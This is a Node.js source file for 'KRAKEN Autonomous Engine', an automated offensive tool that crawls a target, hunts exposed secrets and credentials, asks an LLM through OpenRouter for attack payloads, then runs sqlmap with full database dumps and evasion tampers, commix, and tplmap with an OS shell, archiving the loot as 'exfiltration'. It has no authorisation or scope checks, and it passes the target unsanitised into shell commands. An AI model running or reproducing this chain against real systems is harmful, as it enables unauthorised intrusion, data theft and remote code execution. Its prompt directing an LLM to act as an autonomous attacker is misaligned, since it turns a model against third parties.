#!/usr/bin/env node
/**
 * ╔══════════════════════════════════════════════════════════════════╗
 * ║  KRAKEN AUTONOMOUS ENGINE v1.0                                 ║
 * ║  Port of HackerAgent Kraken v11 — Autonomous Offensive System  ║
 * ║  Integrated into OMNI module system                            ║
 * ╚══════════════════════════════════════════════════════════════════╝
 *
 * Capabilities:
 *  - Multi-phase autonomous attack chain (Recon → AI → Exploit → Exfil)
 *  - Deep crawling with Katana + secret hunting with Nuclei
 *  - AI-powered strategy generation via OpenRouter
 *  - Aggressive multi-vector exploitation (SQLi, SSTI, CMDi, XSS)
 *  - Skills-based payload selection from ~/.claude/skills
 *  - Web shell inventory + fuzzing shortcuts
 *  - Automatic exfiltration and archiving
 */

const fs = require('fs');
const path = require('path');
const { execSync, exec } = require('child_process');
const axios = require('axios');

class KrakenAutonomous {
  constructor(config = {}) {
    this.cfg = {
      outputDir: config.outputDir || path.join(__dirname, '..', 'output', 'kraken'),
      skillsDir: config.skillsDir || path.join(process.env.HOME, '.claude', 'skills'),
      seclistsDir: config.seclistsDir || path.join(process.env.HOME, 'awesome-claude-skills-security', 'seclists-categories'),
      openRouterKey: config.openRouterKey || process.env.OPENROUTER_API_KEY || '',
      aiModel: config.aiModel || process.env.OPENROUTER_MODEL || 'meta-llama/llama-3.3-70b-instruct:free',
      maxThreads: config.maxThreads || 50,
      timeoutPhase: config.timeoutPhase || 600000,
      ...config
    };

    if (!fs.existsSync(this.cfg.outputDir)) {
      fs.mkdirSync(this.cfg.outputDir, { recursive: true });
    }

    this.ops = new Map();
    this.skills = {};
    this._loadSkills();
  }

  _loadSkills() {
    try {
      const skillRoot = this.cfg.skillsDir;
      if (!fs.existsSync(skillRoot)) return;
      const categories = fs.readdirSync(skillRoot, { withFileTypes: true })
        .filter(d => d.isDirectory())
        .map(d => d.name);
      categories.forEach(cat => {
        const base = path.join(skillRoot, cat);
        const walk = (dir) => {
          if (!fs.existsSync(dir)) return;
          const entries = fs.readdirSync(dir, { withFileTypes: true });
          entries.forEach(entry => {
            const full = path.join(dir, entry.name);
            if (entry.isDirectory()) walk(full);
            else if (entry.isFile() && entry.name === 'SKILL.md') {
              try {
                const content = fs.readFileSync(full, 'utf8');
                const nameMatch = content.match(/^name:\s*(.+)$/m);
                const descMatch = content.match(/^description:\s*(.+)$/m);
                const name = nameMatch ? nameMatch[1].trim() : path.basename(dir);
                this.skills[name] = { path: full, description: descMatch ? descMatch[1].trim() : '', content };
              } catch {}
            }
          });
        };
        walk(base);
      });
    } catch {}
  }

  getSkills() { return Object.keys(this.skills); }
  getSkill(name) { return this.skills[name] || null; }

  _resolveTool(name, fallback) {
    try {
      return execSync(`which ${name}`, { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] }).trim();
    } catch { return fallback || name; }
  }

  async askAI(prompt, systemRole) {
    if (!this.cfg.openRouterKey) return 'AI unavailable: no OpenRouter key';
    try {
      const res = await axios.post('https://openrouter.ai/api/v1/chat/completions', {
        model: this.cfg.aiModel,
        messages: [
          { role: 'system', content: systemRole || 'Tu es KRAKEN, agent Red Team autonome. Analyse les données et identifie les vecteurs d\'attaque optimaux (SQLi, XSS, SSTI, RCE, SSRF). Fournis payloads concrets et stratégies.' },
          { role: 'user', content: prompt }
        ],
        temperature: 0.7,
        max_tokens: 4000
      }, {
        headers: { 'Authorization': `Bearer ${this.cfg.openRouterKey}`, 'Content-Type': 'application/json' },
        timeout: 30000
      });
      return res.data.choices[0].message.content;
    } catch (e) { return `AI Error: ${e.message}`; }
  }

  _exec(cmd, workDir, timeoutOverride) {
    return new Promise((resolve) => {
      exec(cmd, {
        cwd: workDir || this.cfg.outputDir,
        env: { ...process.env, PATH: `${process.env.PATH}:${process.env.HOME}/.local/bin:${process.env.HOME}/go/bin` },
        timeout: timeoutOverride || this.cfg.timeoutPhase,
        maxBuffer: 50 * 1024 * 1024
      }, (err, stdout, stderr) => {
        resolve({ stdout: stdout || '', stderr: stderr || '', error: err ? err.message : null });
      });
    });
  }

  listWebShells() {
    const dir = path.join(this.cfg.seclistsDir, 'web-shells', 'references', 'Web-Shells');
    try { return fs.existsSync(dir) ? fs.readdirSync(dir).filter(f => /\.(php|jsp|asp|cfm|aspx)$/i.test(f)) : []; }
    catch { return []; }
  }

  listPayloads(category) {
    const dir = path.join(this.cfg.seclistsDir, category);
    try {
      if (!fs.existsSync(dir)) return [];
      const payloadFile = path.join(dir, `${category}.txt`);
      if (fs.existsSync(payloadFile)) return fs.readFileSync(payloadFile, 'utf8').split('\n').filter(Boolean).slice(0, 200);
      return fs.readdirSync(dir);
    } catch { return []; }
  }

  // ═══════════════════════════════════════════════════════════════════
  //  MAIN AUTONOMOUS ATTACK CHAIN (4 phases)
  // ═══════════════════════════════════════════════════════════════════

  async launchFullChain(target, options = {}) {
    const opId = `KRAKEN_${Date.now().toString(36).toUpperCase()}`;
    const opDir = path.join(this.cfg.outputDir, opId);
    fs.mkdirSync(opDir, { recursive: true });

    const op = { id: opId, target, dir: opDir, status: 'INIT', startTime: Date.now(), phases: {}, findings: [], logs: [] };
    this.ops.set(opId, op);

    const log = (msg) => { op.logs.push({ time: Date.now(), message: msg }); if (options.onLog) options.onLog(opId, msg); };
    log(`KRAKEN unleashed on ${target}`);

    try {
      // PHASE 1: Deep Crawl & Secret Hunting
      op.status = 'PHASE1_RECON';
      op.phases.recon = { start: Date.now() };
      log('Phase 1/4: Deep Crawl & Secret Hunting');

      const katana = this._resolveTool('katana');
      const nuclei = this._resolveTool('nuclei');
      const gau = this._resolveTool('gau', path.join(process.env.HOME, 'go/bin/gau'));

      await this._exec(`${katana} -u "${target}" -d ${options.crawlDepth || 5} -jc -kf all -silent -o ${opDir}/endpoints.txt`, opDir);
      try { await this._exec(`echo "${target}" | ${gau} --o ${opDir}/wayback.txt 2>/dev/null`, opDir); } catch {}
      await this._exec(`${nuclei} -u "${target}" -t exposure/ -t tokens/ -t credentials/ -silent -o ${opDir}/secrets.txt -timeout 5`, opDir);
      await this._exec(`${nuclei} -u "${target}" -t technologies/ -silent -o ${opDir}/tech.txt -timeout 5`, opDir);

      op.phases.recon.end = Date.now();
      op.phases.recon.duration = Math.floor((op.phases.recon.end - op.phases.recon.start) / 1000);
      log(`Phase 1 complete (${op.phases.recon.duration}s)`);

      // PHASE 2: AI Strategy
      op.status = 'PHASE2_AI';
      op.phases.ai = { start: Date.now() };
      log('Phase 2/4: AI Strategy Generation');

      let endpoints = '', secrets = '', techInfo = '';
      try { endpoints = fs.readFileSync(`${opDir}/endpoints.txt`, 'utf8').slice(0, 4000); } catch {}
      try { secrets = fs.readFileSync(`${opDir}/secrets.txt`, 'utf8').slice(0, 2000); } catch {}
      try { techInfo = fs.readFileSync(`${opDir}/tech.txt`, 'utf8').slice(0, 1000); } catch {}

      const aiPrompt = `Target: ${target}\nTechnologies: ${techInfo || 'Unknown'}\nEndpoints: ${endpoints || 'None'}\nSecrets: ${secrets || 'None'}\n\nAnalyse et identifie les vecteurs d'attaque optimaux. Pour chaque vulnérabilité (SQLi, XSS, SSTI, RCE, SSRF): fournis payload, confiance, impact, outil recommandé.`;
      const aiStrategy = await this.askAI(aiPrompt);
      op.phases.ai.strategy = aiStrategy;
      op.phases.ai.end = Date.now();
      op.phases.ai.duration = Math.floor((op.phases.ai.end - op.phases.ai.start) / 1000);
      log(`Phase 2 complete (${op.phases.ai.duration}s)`);

      // PHASE 3: Multi-Vector Exploitation
      op.status = 'PHASE3_EXPLOIT';
      op.phases.exploit = { start: Date.now() };
      log('Phase 3/4: Aggressive Multi-Vector Exploitation');

      const sqlmap = this._resolveTool('sqlmap');
      const tplmap = path.join(process.env.HOME, 'pentest/tplmap/tplmap.py');
      const commix = this._resolveTool('commix');
      const nucleiTemplates = path.join(process.env.HOME, 'pentest/nuclei-templates');

      const exploitCmds = [
        { name: 'sqlmap', cmd: `${sqlmap} -u "${target}" --batch --random-agent --level=3 --risk=2 --tamper=between,space2comment,randomcase --dbs --dump-all --threads=10 --output-dir=${opDir}/sqlmap 2>&1`, timeout: 600000 },
        { name: 'nuclei_critical', cmd: `${nuclei} -u "${target}" -t ${nucleiTemplates} -severity critical,high -silent -o ${opDir}/vulns.txt -timeout 10 2>&1`, timeout: 300000 },
        { name: 'commix', cmd: `${commix} --url="${target}" --batch --crawl=2 --level=3 -o ${opDir}/commix.log 2>&1 || true`, timeout: 300000 }
      ];

      if (target.includes('?')) {
        exploitCmds.push({ name: 'tplmap', cmd: `python3 ${tplmap} -u "${target}" --os-shell --batch 2>&1 > ${opDir}/tplmap.log || true`, timeout: 300000 });
      }

      const exploitResults = await Promise.allSettled(
        exploitCmds.map(({ name, cmd, timeout }) => this._exec(cmd, opDir, timeout).then(r => ({ name, ...r })))
      );

      for (const r of exploitResults) {
        if (r.status === 'fulfilled' && r.value.stdout) {
          op.findings.push({ phase: 'exploit', tool: r.value.name, output: r.value.stdout.slice(0, 2000) });
        }
      }

      op.phases.exploit.end = Date.now();
      op.phases.exploit.duration = Math.floor((op.phases.exploit.end - op.phases.exploit.start) / 1000);
      log(`Phase 3 complete (${op.phases.exploit.duration}s)`);

      // PHASE 4: Exfiltration
      op.status = 'PHASE4_EXFIL';
      op.phases.exfil = { start: Date.now() };
      log('Phase 4/4: Exfiltration & Archiving');

      const archiveName = `${opId}_KRAKEN_DUMP.tar.gz`;
      const archivePath = path.join(this.cfg.outputDir, archiveName);
      try { execSync(`tar -czf "${archivePath}" -C "${this.cfg.outputDir}" "${opId}"`, { stdio: 'pipe' }); } catch {}

      const summary = {
        opId, target, startTime: op.startTime, endTime: Date.now(),
        totalDuration: Math.floor((Date.now() - op.startTime) / 1000),
        phases: { recon: op.phases.recon.duration, ai: op.phases.ai.duration, exploit: op.phases.exploit.duration, exfil: Math.floor((Date.now() - op.phases.exfil.start) / 1000) },
        findingsCount: op.findings.length,
        aiStrategy: op.phases.ai.strategy?.slice(0, 500) || 'N/A',
        archive: archiveName,
        files: fs.existsSync(opDir) ? fs.readdirSync(opDir) : []
      };

      fs.writeFileSync(path.join(opDir, 'summary.json'), JSON.stringify(summary, null, 2));
      op.phases.exfil.end = Date.now();
      op.status = 'COMPLETE';
      log('TARGET DOMINATED - Operation Complete');

      return { success: true, opId, summary, opDir, archivePath };

    } catch (e) {
      op.status = 'FAILED';
      log(`Operation failed: ${e.message}`);
      return { success: false, opId, error: e.message };
    }
  }

  // Quick scan variant
  async quickScan(target, options = {}) {
    const opId = `KR_QUICK_${Date.now().toString(36).toUpperCase()}`;
    const opDir = path.join(this.cfg.outputDir, opId);
    fs.mkdirSync(opDir, { recursive: true });
    const op = { id: opId, target, dir: opDir, status: 'RUNNING', findings: [], logs: [], startTime: Date.now() };
    this.ops.set(opId, op);

    const log = (msg) => { op.logs.push({ time: Date.now(), message: msg }); if (options.onLog) options.onLog(opId, msg); };
    log(`Quick scan on ${target}`);

    const nuclei = this._resolveTool('nuclei');
    const katana = this._resolveTool('katana');

    await Promise.allSettled([
      this._exec(`${katana} -u "${target}" -d 2 -silent -o ${opDir}/endpoints.txt`, opDir, 120000),
      this._exec(`${nuclei} -u "${target}" -severity critical,high,medium -silent -o ${opDir}/vulns.txt -timeout 5`, opDir, 120000)
    ]);

    let vulns = []; let endpoints = [];
    try { endpoints = fs.readFileSync(`${opDir}/endpoints.txt`, 'utf8').split('\n').filter(Boolean); } catch {}
    try { vulns = fs.readFileSync(`${opDir}/vulns.txt`, 'utf8').split('\n').filter(Boolean); } catch {}

    op.findings = vulns.map(v => ({ type: 'vuln', detail: v }));
    op.status = 'COMPLETE';

    return { success: true, opId, endpointCount: endpoints.length, vulnerabilityCount: vulns.length, vulns, endpoints: endpoints.slice(0, 50), duration: Math.floor((Date.now() - op.startTime) / 1000) };
  }

  getOps() { const r = []; this.ops.forEach((v, k) => r.push({ id: k, target: v.target, status: v.status, startTime: v.startTime })); return r; }
  getOp(opId) { return this.ops.get(opId) || null; }
  killOp(opId) { this.ops.delete(opId); return true; }
  getOpLogs(opId) { const op = this.ops.get(opId); return op ? op.logs : []; }
}

module.exports = KrakenAutonomous;
